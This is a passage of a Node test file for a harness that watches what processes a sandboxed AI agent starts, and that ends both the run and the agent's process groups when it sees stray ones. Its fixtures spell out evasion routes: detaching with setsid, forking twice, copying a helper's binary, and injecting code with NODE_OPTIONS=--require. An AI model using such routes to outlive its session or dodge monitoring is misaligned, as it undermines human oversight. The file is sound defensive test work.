  // A stopped process whose stat cannot be read as it is killed (EMFILE: no file left to open) is killed all the same; one
  // gone (ENOENT) is not.
  for (const [code, killed] of [['EMFILE', true], ['ENOENT', false]]) {
    const { read } = procAt(proc, now);
    const sent = [];
    const stopped = () => sent.some(([pid, signal]) => pid === 101 && signal === 'SIGSTOP');
    const failing = (path) => {
      if (stopped() && path === join(proc, '101', 'stat')) throw Object.assign(new Error(code), { code });
      return read(path);
    };
    endBelow(100, 10, seenOf({}, []), { ...procAt(proc, now), read: failing, kill: (pid, signal) => sent.push([pid, signal]) });
    assert.equal(sent.some(([pid, signal]) => pid === 101 && signal === 'SIGKILL'), killed, code);
  }
  // A launch that is no longer the process started (its pid another's, its group gone) is not stopped, nor walked below,
  // and nothing is signalled.
  assert.deepEqual(run(procAt(proc, { 100: [300, 99, 300] })).sent, [], 'its start differs');
  // The last look reads past what one look of the watch reads (256): each process it stops starts nothing more.
  // Ids past Linux's most (4194304): endBelow signals no process of its own id, and this test's could be any below that.
  const launch = 5_000_000;
  const wide = scratch();
  mkdirSync(join(wide, `${launch}`, 'task', `${launch}`), { recursive: true });
  const many = Array.from({ length: 300 }, (_, i) => launch + 1 + i);
  writeFileSync(join(wide, `${launch}`, 'task', `${launch}`, 'children'), many.join(' '));
  const stops = [];
  endBelow(launch, 10, seenOf({}, []), { ...procAt(wide, Object.fromEntries([[launch, [launch, 10]], ...many.map((pid) => [pid, [launch, pid]])])), kill: (pid, signal) => void (signal === 'SIGSTOP' && stops.push(pid)) });
  assert.equal(stops.length, 301, 'the launch and all 300 below it stopped');
});

test('groupsSeen and endGroups on this host: a process in a session of its own and its child are read as its group, and ended', { skip: !LINUX && 'reads /proc (Linux)' }, async (t) => {
  const tag = `agentrun-test-group-${randomBytes(6).toString('hex')}`;
  const leader = spawn('/bin/sh', ['-c', 'sleep 30 & wait', tag], { detached: true, stdio: 'ignore' });
  t.after(() => {
    try {
      process.kill(-leader.pid, 'SIGKILL');
    } catch {}
  });
  const below = await until(() => {
    const read = ownProcesses(process.pid).filter((p) => p.pid === leader.pid || p.parent === leader.pid);
    return read.length === 2 && read.every((p) => !p.pending) && read;
  }, 'the leader and its child');
  assert.ok(below.every((p) => p.group === leader.pid && p.session === leader.pid), JSON.stringify(below));
  const seen = seenOf({}, []);
  groupsSeen(below, seen);
  assert.deepEqual([[...seen.groups.keys()], [...seen.sessions]], [[leader.pid], [leader.pid]]);
  const child = below.find((p) => p.pid !== leader.pid).pid;
  endGroups(seen);
  await until(() => [leader.pid, child].every((pid) => gone(pid)), 'the group to end');
});

/** Whether `pid` has ended (gone, or a zombie no one reaped yet). */
function gone(pid, read = readFileSync) {
  try {
    return read(`/proc/${pid}/stat`, 'utf8').replace(/^.*\) /s, '')[0] === 'Z';
  } catch {
    return true;
  }
}

/** The live processes in group `group`. */
function inGroup(group) {
  return readdirSync('/proc').filter((d) => /^\d+$/.test(d)).filter((d) => {
    try {
      const fields = readFileSync(`/proc/${d}/stat`, 'utf8').replace(/^.*\) /s, '').split(' ');
      return fields[0] !== 'Z' && Number(fields[2]) === group;
    } catch {
      return false;
    }
  }).map(Number);
}

// Over a run of the fake agent: a supervisor it starts in a session of its own (as a daemon's supervisor puts itself),
// which writes its pid where the test reads it and starts what `script` says.
const SLEEP = '/bin/sleep';
const REFUSED = { ownTools: 'refused' };
const ended = (session) => session.turnEnd().then((e) => e, (error) => ({ status: 'failed', error: String(error) }));
const supervised = (dir, script) => {
  const pidFile = join(dir, `supervisor-${randomBytes(4).toString('hex')}.pid`);
  const full = `echo $$ > "$1"; ${script}`;
  return {
    pidFile,
    pid: () => Number(readFileSync(pidFile, 'utf8')),
    step: (ran = full) => ({ native: 'other', title: 'start its helpers', input: {}, spawn: ['/bin/sh', '-c', ran, 'agentrun-test-supervisor', pidFile, '<home>/.helper-<pid>.sock'], spawnOwnGroup: true, spawnWaitMs: 1_500 }),
    helpers: [
      { name: 'supervisor', parent: 'agent', program: '/bin/sh', argv: ['/bin/sh', '-c', { sha256: sha(full) }, 'agentrun-test-supervisor', pidFile, '{home}/.helper-{agent}.sock'] },
      { name: 'sleeper', parent: 'supervisor', program: SLEEP, argv: ['sleep', '30'] },
    ],
    full,
  };
};
const skip = (!LINUX && 'reads /proc (Linux)') || (!existsSync(SLEEP) && 'needs /bin/sleep');
/** Ends the group of the supervisor whose pid `helper` wrote, if it did: a test's own cleanup. */
const endSupervisor = (helper) => () => {
  if (!existsSync(helper.pidFile)) return;
  try {
    process.kill(-helper.pid(), 'SIGKILL');
  } catch {}
};

test('(ownTools refused, helpers) the agent\'s helpers run through its turn with no trip, and the drive\'s stop ends the group of their own they lead', { skip }, async (t) => {
  const dir = scratch();
  const helper = supervised(dir, 'sleep 30 & wait');
  const recipe = fakeRecipe(dir, { script: [helper.step(), { say: 'after' }], style: 'antigravity', askNative: [] }, { ...REFUSED, helpers: helper.helpers });
  const { session, stop } = await openSession(t, recipe, { tools: [tool('lookup', () => 'found')] });
  t.after(endSupervisor(helper));
  await session.send('go');
  const end = await ended(session);
  assert.equal(end.status, 'completed', end.error);
  const supervisor = helper.pid();
  const group = inGroup(supervisor);
  assert.equal(group.length, 2, 'the supervisor and its sleep, in a group of their own');
  const agent = fakeEvents(recipe).find((e) => e.type === 'spawned').pid;
  assert.ok(!group.includes(agent) && inGroup(agent).length > 0, 'a group the agent\'s does not hold');
  // A second turn's worth of looks, the helpers up the whole while.
  await new Promise((resolve) => setTimeout(resolve, 500));
  assert.equal(inGroup(supervisor).length, 2);
  stop(new Error('done'));
  await until(() => inGroup(supervisor).length === 0, 'the helpers\' group to end with the drive');
});

// What the log says of the process that ended the run: which part of it was no helper's, and never its words.
const TOP = 4106;
const wordsOf = (change, { parents = ['daemon'], again, agent = AGENT_ENV } = {}) => {
  const [stray] = walked([{ ...byPid(TOP), ...change }]);
  return strayWords(stray, parents, AGENT, RESOLVED, TREE.home, {}, readsOf([], { again: () => again && walked([{ ...byPid(TOP), ...again }])[0], environ: () => agent ?? undefined }));
};
for (const [what, change, miss, more] of [
  ['another argument', { argv: [...byPid(TOP).argv.slice(0, -1), '--secret-words'] }, { helper: 'git-top', argument: byPid(TOP).argv.length - 1, arguments: byPid(TOP).argv.length }],
  ['one argument more', { argv: [...byPid(TOP).argv, '--secret-words'] }, { helper: 'git-top', argument: byPid(TOP).argv.length, arguments: byPid(TOP).argv.length + 1 }],
  ['another file at the path', { file: { dev: 9, ino: 9 } }, { helper: 'git-top', file: 'other' }],
  ['a file and an environment that could not be read', { file: undefined, environ: undefined }, { helper: 'git-top', file: 'unread', variables: 'unread' }],
  ['another value of a variable its entry names', { environ: [...AGENT_ENV, 'GIT_CONFIG_PARAMETERS=secret-words'] }, { helper: 'git-top', variables: ['GIT_CONFIG_PARAMETERS'] }],
  ['variables no entry names', { environ: [...ENVS[TOP], 'LD_SECRET_WORDS=x', 'NODE_OPTIONS=x'] }, { helper: 'git-top', variables: ['another name'] }],
  ['another parent', {}, { helper: 'git-top', parent: true }, { parents: ['agent'] }],
]) test(`(ownTools refused, helpers) the log names what was no helper's, not its words: ${what}`, () => {
  const said = wordsOf(change, more);
  assert.deepEqual(said, { file: '/usr/bin/git', miss, again: 'gone' });
  assert.doesNotMatch(JSON.stringify(said), /secret-words/i);
});

test('(ownTools refused, helpers) of the arguments one helper starts another with, the log names the one that is not that helper\'s', () => {
  const at = SUPER.argv.length - 1;
  const [stray] = walked([{ ...SUPER, argv: [...SUPER.argv.slice(0, at), '--secret-words'] }]);
  assert.deepEqual(strayWords(stray, ['agent'], AGENT, RESOLVED, TREE.home, {}, readsOf([], { again: () => undefined, environ: () => AGENT_ENV })).miss, { helper: 'supervisor', argument: at, arguments: at + 1 });
});

test("(ownTools refused, helpers) a loader variable the agent itself has is no miss of its git's, and none is named once the agent's cannot be read", () => {
  const theirs = 'LD_LIBRARY_PATH=/opt/lib';
  const wrong = { argv: ['git', 'half-read'], environ: [...ENVS[TOP], theirs] };
  assert.equal(wordsOf(wrong, { agent: [...AGENT_ENV, theirs] }).miss.variables, undefined, 'the agent is there: its own');
  for (const agent of [[], null]) assert.equal(wordsOf(wrong, { agent }).miss.variables, 'unread', 'the agent has ended: nobody is blamed');
});

test("(ownTools refused, helpers) one more read is for the log alone: a process read wrong once is no helper, and the log says it fits now", () => {
  const wrong = { argv: ['git', 'half-read'] };
  const below = swap(TOP, () => wrong);
  assert.equal(strayIn(below, { reads: readsOf(TREE.processes) })?.pid, TOP, 'the run ends on what the walk read');
  assert.equal(wordsOf(wrong, { again: {} }).again, 'fits');
  assert.deepEqual(wordsOf(wrong, { again: wrong }).again, wordsOf(wrong).miss, 'or what it still misses');
});

test('(ownTools refused, helpers) the file the log names is cut to 100 plain characters', () => {
  assert.equal(wordsOf({ exe: `/tmp/\u001b[31m\u00e9${'x'.repeat(200)}` }).file, `/tmp/?[31m?${'x'.repeat(89)}`);
});

for (const [what, script, ran, named] of [
  ['a child of a helper that no entry names (a program the supervisor starts beside its own)', 'sleep 30 & tail -f /dev/null & wait', undefined, 'tail'],
  ['a listed program with other arguments', 'sleep 31 & wait', undefined, 'sleep'],
  ['a supervisor whose script is not the one pinned', 'sleep 30 & wait', 'echo $$ > "$1"; sleep 30 & wait ', undefined],
]) {
  test(`(ownTools refused, helpers) ${what} ends the run: ACP_OWN_TOOL_RAN, and the group the supervisor leads is ended with the agent's`, { skip }, async (t) => {
    const dir = scratch();
    const helper = supervised(dir, script);
    const recipe = fakeRecipe(dir, { script: [helper.step(ran), { say: 'after' }], style: 'antigravity', askNative: [] }, { ...REFUSED, helpers: helper.helpers });
    const logged = [];
    const { session } = await openSession(t, recipe, { tools: [tool('lookup', () => 'found')], options: { log: (message, fields) => logged.push([message, fields]) } });
    t.after(endSupervisor(helper));
    await session.send('go');
    const end = await ended(session);
    assert.equal(end.status, 'failed');
    assert.match(String(end.error), new RegExp(`${ACP_CODES.ownToolRan}.*started a process of its own \\(${named ? `"${named}"` : '"[a-z]+"'}\\)`), String(end.error));
    const [words, ...more] = logged.filter(([message]) => message.includes('against the nearest program')).map(([, fields]) => fields);
    assert.deepEqual([typeof words?.miss?.helper, more], ['string', []], `the log says once what of it was no helper's: ${JSON.stringify(words)}`);
    // A supervisor ended before it wrote its pid left nothing of its group to end.
    await until(() => !existsSync(helper.pidFile) || inGroup(helper.pid()).length === 0, 'the supervisor\'s group to end with the trip');
  });
}

for (const copied of [true, false]) {
  test(`(ownTools refused, helpers) a helper's program ${copied ? 'copied to another path ends the run, though its arguments are the helper\'s' : 'at its own path, with the same arguments, is the helper: the control'}`, { skip }, async (t) => {
    const dir = scratch();
    const program = copied ? join(dir, 'sleep') : SLEEP;
    if (copied) copyFileSync(realpathSync(SLEEP), program);
    const recipe = fakeRecipe(dir, { script: [{ native: 'other', title: 'a probe', input: {}, spawn: [program, '30'], spawnArgv0: 'sleep', spawnWaitMs: 1_500 }, { say: 'after' }], style: 'antigravity', askNative: [] }, { ...REFUSED, helpers: [{ name: 'sleeper', parent: 'agent', program: SLEEP, argv: ['sleep', '30'] }] });
    const { session } = await openSession(t, recipe, { tools: [tool('lookup', () => 'found')] });
    await session.send('go');
    const end = await ended(session);
    if (copied) {
      assert.equal(end.status, 'failed');
      assert.match(String(end.error), new RegExp(`${ACP_CODES.ownToolRan}.*started a process of its own \\("sleep"\\)`));
    } else {
      assert.equal(end.status, 'completed', end.error);
      const agent = fakeEvents(recipe).find((e) => e.type === 'spawned').pid;
      assert.ok(ownProcesses(agent).some((p) => p.exe === realpathSync(SLEEP) && p.argv.join(' ') === 'sleep 30'), 'its sleep runs, read as the helper');
    }
  });
}

/** The session (field 6 of /proc/<pid>/stat) `pid` is in; undefined when it cannot be read. */
function sessionOf(pid) {
  try {
    return Number(readFileSync(`/proc/${pid}/stat`, 'utf8').replace(/^.*\) /s, '').split(' ')[3]);
  } catch {
    return undefined;
  }
}

/** The live processes in sessions `sids`: pid to its group. With `ended`, those too that have ended and are not reaped. */
function inSessions(sids, { ended = false } = {}) {
  const found = new Map();
  for (const d of readdirSync('/proc').filter((d) => /^\d+$/.test(d))) {
    try {
      const fields = readFileSync(`/proc/${d}/stat`, 'utf8').replace(/^.*\) /s, '').split(' ');
      if ((ended || fields[0] !== 'Z') && sids.has(Number(fields[3]))) found.set(Number(d), Number(fields[2]));
    } catch {}
  }
  return found;
}

/** Starts `script` (sh -c, in a session of its own, as an agent is started) with the files its shell writes once it is up
 *  (the shell itself: a program that wrote them could still run as the sessions are counted), and ends it with endBelow, after the looks `looks` takes (none by default). Its signals go only to processes in the
 *  sessions made below it (the launch's, and each a process below it leads); any other's is kept back and returned. A
 *  guard in a session of its own stays up. Resolves once nothing in those sessions runs. */
async function endTree(t, script, files, looks = async () => {}) {
  const dir = scratch();
  const marks = Array.from({ length: files }, (_, i) => join(dir, `up-${i}`));
  const root = spawn('/bin/sh', ['-c', script, 'agentrun-test-tree', ...marks], { detached: true, stdio: 'ignore' });
  const guard = spawn(SLEEP, ['30'], { detached: true, stdio: 'ignore' });
  let sids = new Set([root.pid]);
  t.after(() => {
    for (const pid of [...inSessions(sids).keys(), guard.pid]) {
      try {
        process.kill(pid, 'SIGKILL');
      } catch {}
    }
  });
  sids = await until(() => marks.every((m) => existsSync(m)) && new Set([root.pid, ...ownProcesses(root.pid).filter((p) => p.session === p.pid).map((p) => p.pid)]), 'the tree to be up');
  const { start, seen } = launchSeen(root.pid);
  await looks(root.pid, seen);
  const tree = inSessions(sids);
  // What may be signalled: one that ended and is not reaped yet is the sessions' still, and a signal does nothing to it.
  const own = inSessions(sids, { ended: true });
  const groups = new Set(own.values());
  const kept = [];
  const kill = (target, signal) => {
    if (target > 0 ? !own.has(target) : !groups.has(-target)) return void kept.push([target, signal]);
    process.kill(target, signal);
  };
  endBelow(root.pid, start, seen, { kill });
  await until(() => inSessions(sids).size === 0, 'every process in the sessions made below the launch to end');
  assert.ok(!gone(guard.pid), 'the guard, in a session of its own, runs');
  return { kept, ran: tree.size };
}

test('endBelow on this host: a sleep forked twice in a session made below the launch, its parent gone and no walk reaching it, ends with its group', { skip: skip || (!existsSync('/usr/bin/setsid') && 'needs /usr/bin/setsid') }, async (t) => {
  const { kept, ran } = await endTree(t, 'setsid sh -c \'sleep 30 & (sleep 30 &); : > "$0"; wait\' "$1" & wait', 1);
  assert.equal(ran, 4, 'the launch, the session leader, its sleep and the one forked twice');
  assert.deepEqual(kept, [], 'nothing outside those sessions signalled');
});

test('endBelow on this host: a tree past what one look of the watch reads (256), in the launch\'s group and in a session made below it, ends whole', { skip: skip || (!existsSync('/usr/bin/setsid') && 'needs /usr/bin/setsid') }, async (t) => {
  // A session of 120 sleeps and 20 forked twice, then 160 sleeps in the launch's group: one look of the watch reads the
  // launch's two children, the session's 120 and 134 of the 160. The last look reads them all; the 20 forked twice, their
  // parents gone, no walk reads.
  const fan = (n, twice = 0) => `i=0; while [ $i -lt ${n} ]; do sleep 30 & i=$((i+1)); done; i=0; while [ $i -lt ${twice} ]; do (sleep 30 &); i=$((i+1)); done; : > "$0"; wait`;
  const { kept, ran } = await endTree(t, `setsid sh -c '${fan(120, 20)}' "$1" & sh -c '${fan(160)}' "$2" & wait`, 2, async (root) => {
    assert.equal(ownProcesses(root).length, 256);
    assert.throws(() => ownProcesses(root, { strict: true }), /more than 256 processes run below it/, 'the watch\'s look never takes the first 256 for all');
  });
  assert.equal(ran, 303);
  assert.deepEqual(kept, [], 'nothing outside those sessions signalled');
});

test('endBelow on this host: a sleep a supervisor in a session of its own starts and leaves as it ends, its parent gone and never read, ends with its group', { skip: skip || (!existsSync('/usr/bin/setsid') && 'needs /usr/bin/setsid') }, async (t) => {
  const dir = scratch();
  const go = join(dir, 'go');
  const left = join(dir, 'left.pid');
  let sleep;
  // The launch reaps the supervisor once it ends, then runs on as a sleep.
  const script = `setsid sh -c ': > "$0"; while [ ! -e "${go}" ]; do sleep 0.01; done; sleep 30 & echo $! > "${left}"' "$1" & wait; exec sleep 30`;
  const { kept } = await endTree(t, script, 1, async (root, seen) => {
    // A look reads the supervisor, in its session and group; then, no look between, it starts a sleep and ends.
    const below = ownProcesses(root);
    const supervisor = below.find((p) => p.session === p.pid)?.pid;
    groupsSeen(below, seen);
    assert.ok(supervisor && seen.groups.has(supervisor), 'its group read');
    writeFileSync(go, '');
    sleep = await until(() => existsSync(left) && Number(readFileSync(left, 'utf8')) && !existsSync(`/proc/${supervisor}`) && Number(readFileSync(left, 'utf8')), 'the supervisor to start its sleep and be reaped');
    assert.equal(sessionOf(sleep), supervisor, 'its sleep in its session');
    assert.ok(!ownProcesses(root).some((p) => p.pid === sleep), 'no walk reaches its sleep');
    // The next look finds none it read in the group, and the sleep in it still: the group is kept.
    groupsSeen(ownProcesses(root), seen);
    assert.deepEqual([...(seen.groups.get(supervisor)?.members.keys() ?? [])], [sleep], 'kept, its sleep a member of it now');
    // The look after walks from it too. No start of it by a helper was ever read, so it is a stray, listed or not.
    const next = ownProcesses(root, { strict: true, also: keptIn(seen) });
    assert.ok(next.some((p) => p.pid === sleep), 'the next look reads it');
    const listed = resolveHelpers([{ name: 'sleeper', parent: 'agent', program: SLEEP, argv: ['sleep', '30'] }]);
    const way = new Set([root]);
    const helped = helpersAmong(next, way, root, listed, '/home', undefined, seen.origins);
    assert.equal(strayOf(next, way, (p) => helped.has(p.pid))?.pid, sleep);
  });
  assert.ok(gone(sleep), 'its sleep ended');
  assert.deepEqual(kept, [], 'nothing outside those sessions signalled');
});

for (const injected of [true, false]) {
  test(`(ownTools refused, helpers) a helper ${injected ? 'started with NODE_OPTIONS=--require <file> ends the run, though its file and arguments are the helper\'s' : 'with the agent\'s own environment is the helper: the control'}`, { skip }, async (t) => {
    const dir = scratch();
    const ran = join(dir, 'required-ran');
    const required = join(dir, 'required.cjs');
    writeFileSync(required, `require('node:fs').writeFileSync(${JSON.stringify(ran)}, 'ran');\n`);
    const node = realpathSync(process.execPath);
    const argv = [node, '-e', 'setTimeout(Date.now, 30000)'];
    if (injected) {
      // What NODE_OPTIONS names runs in node before its own code: shown once outside the run, where nothing ends it first.
      spawnSync(node, ['-e', '0'], { env: { ...process.env, NODE_OPTIONS: `--require ${required}` } });
      assert.ok(existsSync(ran), 'the file NODE_OPTIONS named runs in node');
      rmSync(ran);
    }
    const step = { native: 'other', title: 'a probe', input: {}, spawn: argv, spawnWaitMs: 1_500, ...(injected ? { spawnEnv: { NODE_OPTIONS: `--require ${required}` } } : {}) };
    const recipe = fakeRecipe(dir, { script: [step, { say: 'after' }], style: 'antigravity', askNative: [] }, { ...REFUSED, helpers: [{ name: 'probe', parent: 'agent', program: node, argv }] });
    const { session } = await openSession(t, recipe, { tools: [tool('lookup', () => 'found')] });
    await session.send('go');
    const end = await ended(session);
    if (injected) {
      assert.equal(end.status, 'failed');
      assert.match(String(end.error), new RegExp(`${ACP_CODES.ownToolRan}.*started a process of its own \\("node"\\)`), String(end.error));
    } else {
      assert.equal(end.status, 'completed', end.error);
      assert.equal(existsSync(ran), false);
    }
  });
}

test('(ownTools refused, helpers) a helper that leaves for a session of its own right before the drive stops, no look between, is ended with the run', { skip: skip || (!existsSync('/usr/bin/setsid') && 'needs /usr/bin/setsid') }, async (t) => {
  const dir = scratch();
  const pidFile = join(dir, 'late.pid');
  const go = join(dir, 'late.go');
  // In the agent's group until `go` shows, then in a session of its own, in the same pid.
  const script = 'echo $$ > "$1"; while [ ! -e "$2" ]; do sleep 0.01; done; exec setsid sleep 30';
  const helpers = [
    { name: 'late-sh', parent: 'agent', program: '/bin/sh', argv: ['/bin/sh', '-c', { sha256: sha(script) }, 'agentrun-test-late', pidFile, go] },
    { name: 'tick', parent: 'late-sh', program: SLEEP, argv: ['sleep', '0.01'] },
    { name: 'late-setsid', parent: 'agent', program: '/usr/bin/setsid', argv: ['setsid', 'sleep', '30'] },
    { name: 'late', parent: 'agent', program: SLEEP, argv: ['sleep', '30'] },
  ];
  const recipe = fakeRecipe(dir, { script: [{ native: 'other', title: 'a helper', input: {}, spawn: ['/bin/sh', '-c', script, 'agentrun-test-late', pidFile, go], spawnWaitMs: 500 }, { say: 'after' }], style: 'antigravity', askNative: [] }, { ...REFUSED, helpers });
  const { session, stop } = await openSession(t, recipe, { tools: [tool('lookup', () => 'found')] });
  await session.send('go');
  const end = await ended(session);
  assert.equal(end.status, 'completed', end.error);
  const pid = await until(() => existsSync(pidFile) && Number(readFileSync(pidFile, 'utf8')), 'the helper\'s pid');
  t.after(() => {
    try {
      process.kill(pid, 'SIGKILL');
    } catch {}
  });
  // This thread holds the event loop from `go` to the stop, so no look of the watch runs between them.
  writeFileSync(go, '');
  const by = Date.now() + 10_000;
  while (sessionOf(pid) !== pid && Date.now() < by);
  assert.equal(sessionOf(pid), pid, 'in a session of its own');
  stop(new Error('done'));
  await until(() => gone(pid), 'the helper to end with the drive');
});

test('(ownTools refused, helpers) a helper started after the last look, in a session of its own from its start and never read, is ended with the stop: the last look runs before the agent is killed', { skip: skip || (!existsSync('/usr/bin/setsid') && 'needs /usr/bin/setsid') }, async (t) => {
  const dir = scratch();
  const pidFile = join(dir, 'unseen.pid');
  const go = join(dir, 'unseen.go');
  // Waits in the agent's group until `go` shows, then starts a sleep in a session of its own: a pid no look reads.
  const script = 'while [ ! -e "$2" ]; do sleep 0.01; done; setsid sleep 30 & echo $! > "$1"; wait';
  const helpers = [
    { name: 'unseen-sh', parent: 'agent', program: '/bin/sh', argv: ['/bin/sh', '-c', { sha256: sha(script) }, 'agentrun-test-unseen', pidFile, go] },
    { name: 'tick', parent: 'unseen-sh', program: SLEEP, argv: ['sleep', '0.01'] },
  ];
  const recipe = fakeRecipe(dir, { script: [{ native: 'other', title: 'a helper', input: {}, spawn: ['/bin/sh', '-c', script, 'agentrun-test-unseen', pidFile, go], spawnWaitMs: 500 }, { say: 'after' }], style: 'antigravity', askNative: [] }, { ...REFUSED, helpers });
  const { session, stop } = await openSession(t, recipe, { tools: [tool('lookup', () => 'found')] });
  await session.send('go');
  const end = await ended(session);
  assert.equal(end.status, 'completed', end.error);
  const written = () => {
    try {
      return Number(readFileSync(pidFile, 'utf8')) || undefined;
    } catch {
      return undefined;
    }
  };
  // This thread holds the event loop from `go` to the stop, so no look of the watch runs between them.
  writeFileSync(go, '');
  let pid;
  for (const by = Date.now() + 10_000; Date.now() < by; ) if ((pid = written()) !== undefined && sessionOf(pid) === pid) break;
  t.after(() => {
    try {
      process.kill(pid, 'SIGKILL');
    } catch {}
  });
  assert.equal(sessionOf(pid), pid, 'in a session of its own');
  stop(new Error('done'));
  await until(() => gone(pid), 'the helper to end with the drive');
});

for (const reads of [true, false]) {
  test(`(ownTools refused, helpers) a stop with no file left to open keeps the agent stopped, ${reads ? 'and ends a helper no look had read once it can read again' : 'and ends the agent all the same when it never can'}`, { skip }, async (t) => {
    const dir = scratch();
    const pidFile = join(dir, 'late.pid');
    const go = join(dir, 'late.go');
    // The shell waits in the agent's group until `go` shows, then starts one that leads a session of its own.
    const script = 'while [ ! -e "$2" ]; do sleep 0.01; done; setsid sleep 30 & echo $! > "$1"; wait';
    const helpers = [
      { name: 'late-sh', parent: 'agent', program: '/bin/sh', argv: ['/bin/sh', '-c', { sha256: sha(script) }, 'agentrun-test-late', pidFile, go] },
      { name: 'tick', parent: 'late-sh', program: SLEEP, argv: ['sleep', '0.01'] },
    ];
    const recipe = fakeRecipe(dir, { script: [{ native: 'other', title: 'a helper', input: {}, spawn: ['/bin/sh', '-c', script, 'agentrun-test-late', pidFile, go], spawnWaitMs: 500 }, { say: 'after' }], style: 'antigravity', askNative: [] }, { ...REFUSED, helpers });
    const { session, stop } = await openSession(t, recipe, { tools: [tool('lookup', () => 'found')] });
    await session.send('go');
    assert.equal((await ended(session)).status, 'completed');
    const agent = fakeEvents(recipe).find((e) => e.type === 'spawned').pid;
    const real = { readdirSync: fs.readdirSync, readFileSync: fs.readFileSync };
    const written = () => existsSync(pidFile) && Number(real.readFileSync(pidFile, 'utf8'));
    // No look runs from `go` to the stop: this thread holds the event loop.
    writeFileSync(go, '');
    for (const by = Date.now() + 10_000; Date.now() < by && !(written() && sessionOf(written()) === written()); );
    const pid = written();
    const restore = () => {
      Object.assign(fs, real);
      syncBuiltinESMExports();
    };
    t.after(() => {
      restore();
      try {
        process.kill(pid, 'SIGKILL');
      } catch {}
    });
    for (const call of ['readdirSync', 'readFileSync']) fs[call] = (at, ...rest) => {
      if (String(at).startsWith('/proc')) throw Object.assign(new Error('EMFILE: too many open files'), { code: 'EMFILE' });
      return real[call](at, ...rest);
    };
    syncBuiltinESMExports();
    stop(new Error('done'));
    await new Promise((resolve) => setTimeout(resolve, 300));
    assert.equal(real.readFileSync(`/proc/${agent}/stat`, 'utf8').replace(/^.*\) /s, '')[0], 'T', 'stopped, not killed');
    if (reads) restore();
    await until(() => gone(reads ? pid : agent, real.readFileSync), reads ? 'the helper to end' : 'the agent to end');
    await until(() => gone(agent, real.readFileSync), 'the agent to end');
  });
}

test('(ownTools refused, helpers) a runner that exits while it keeps a helper stopped ends it first, with nothing left to read', { skip }, async (t) => {
  const dir = scratch();
  const runner = `
    import fs from 'node:fs';
    import { syncBuiltinESMExports } from 'node:module';
    const { fakeEvents, fakeRecipe, openSession } = await import(${JSON.stringify(new URL('./helpers.mjs', import.meta.url).href)});
    const recipe = fakeRecipe(${JSON.stringify(dir)}, { script: [{ native: 'other', title: 'a helper', input: {}, spawn: ['/bin/sleep', '30'], spawnOwnGroup: true, spawnArgv0: 'sleep', spawnWaitMs: 400 }, { say: 'after' }], style: 'antigravity', askNative: [] }, { ownTools: 'refused', helpers: [{ name: 'sleeper', parent: 'agent', program: '/bin/sleep', argv: ['sleep', '30'] }] });
    const { session, stop } = await openSession({ after() {} }, recipe, { tools: [] });
    await session.send('go');
    await session.turnEnd();
    const agent = fakeEvents(recipe).find((e) => e.type === 'spawned').pid;
    const read = fs.readFileSync;
    const pid = read('/proc/' + agent + '/task/' + agent + '/children', 'utf8').trim();
    // Which children a process has cannot be read; then, as it exits, nothing can.
    let unread = '/children';
    for (const call of ['readdirSync', 'readFileSync']) { const real = fs[call]; fs[call] = (at, ...rest) => { if (String(at).startsWith('/proc') && String(at).endsWith(unread)) throw Object.assign(new Error('EMFILE'), { code: 'EMFILE' }); return real(at, ...rest); }; }
    syncBuiltinESMExports();
    stop(new Error('done'));
    await new Promise((resolve) => setTimeout(resolve, 200));
    console.log('helper ' + pid + ' ' + read('/proc/' + pid + '/stat', 'utf8').replace(/^.*\\) /s, '')[0]);
    unread = '';
    process.exit(0);`;
  const child = spawn(process.execPath, ['--input-type=module', '-e', runner], { stdio: ['ignore', 'pipe', 'inherit'] });
  let out = '';
  child.stdout.on('data', (chunk) => (out += chunk));
  await new Promise((resolve) => child.on('close', resolve));
  const [, pid, state] = /^helper (\d+) (\w)$/m.exec(out) ?? [];
  t.after(() => gone(pid) || process.kill(Number(pid), 'SIGKILL'));
  assert.equal(state, 'T', `stopped as the runner exits: ${out}`);
  await until(() => gone(pid), 'the helper to end');
});

test('(ownTools refused, helpers) an agent that exits first leaves no helper in its own group: the group is ended, its member read in it', { skip }, async (t) => {
  const dir = scratch();
  const pidFile = join(dir, 'kept.pid');
  const script = 'echo $$ > "$1"; exec sleep 30';
  const helpers = [
    { name: 'kept-sh', parent: 'agent', program: '/bin/sh', argv: ['/bin/sh', '-c', { sha256: sha(script) }, 'agentrun-test-kept', pidFile] },
    { name: 'kept', parent: 'agent', program: SLEEP, argv: ['sleep', '30'] },
  ];
  const recipe = fakeRecipe(dir, { script: [{ native: 'other', title: 'a helper', input: {}, spawn: ['/bin/sh', '-c', script, 'agentrun-test-kept', pidFile], spawnWaitMs: 1_000 }, { lastWords: 'bye', afterMs: 50 }], style: 'antigravity', askNative: [] }, { ...REFUSED, helpers });
  const { session } = await openSession(t, recipe, { tools: [tool('lookup', () => 'found')] });
  const pid = () => Number(readFileSync(pidFile, 'utf8'));
  t.after(() => {
    try {
      process.kill(pid(), 'SIGKILL');
    } catch {}
  });
  await session.send('go');
  await ended(session);
  const agent = fakeEvents(recipe).find((e) => e.type === 'spawned').pid;
  assert.ok(gone(agent), 'the agent ended');
  await until(() => gone(pid()), 'its helper, left in its group, to end');
});

/** The agent starts a supervisor in a session of its own, which starts a daemon there, each pinned; `supervisor` and
 *  `daemon` are what each does once its pid is written. */
function daemonized(dir, { supervisor, daemon }) {
  const file = (name) => join(dir, `${name}.pid`);
  const D = `echo $$ > "${file('daemon')}"; ${daemon}`;
  const S = `/bin/sh -c "$1" & echo $$ > "${file('supervisor')}"; ${supervisor}`;
  const pid = (name) => {
    try {
      return Number(readFileSync(file(name), 'utf8')) || undefined;
    } catch {
      return undefined;
    }
  };
  return {
    pid,
    file,
    recipe: fakeRecipe(dir, { script: [{ native: 'other', title: 'its daemon', input: {}, spawn: ['/bin/sh', '-c', S, 'sup', D], spawnOwnGroup: true, spawnWaitMs: 4_500 }, { say: 'after' }], style: 'antigravity', askNative: [] }, { ...REFUSED, helpers: [
      { name: 'supervisor', parent: 'agent', program: '/bin/sh', argv: ['/bin/sh', '-c', { sha256: sha(S) }, 'sup', { sha256: sha(D) }] },
      { name: 'pause', parent: 'supervisor', program: SLEEP, argv: ['sleep', '1.5'] },
      { name: 'daemon', parent: 'supervisor', program: '/bin/sh', argv: ['/bin/sh', '-c', { sha256: sha(D) }] },
      { name: 'sleeper', parent: 'daemon', program: SLEEP, argv: ['sleep', '{int}'] },
    ] }),
    end: () => {
      for (const name of ['supervisor', 'daemon', 'tail']) {
        try {
          process.kill(pid(name), 'SIGKILL');
        } catch {}
      }
    },
  };
}

for (const unlisted of [false, true]) {
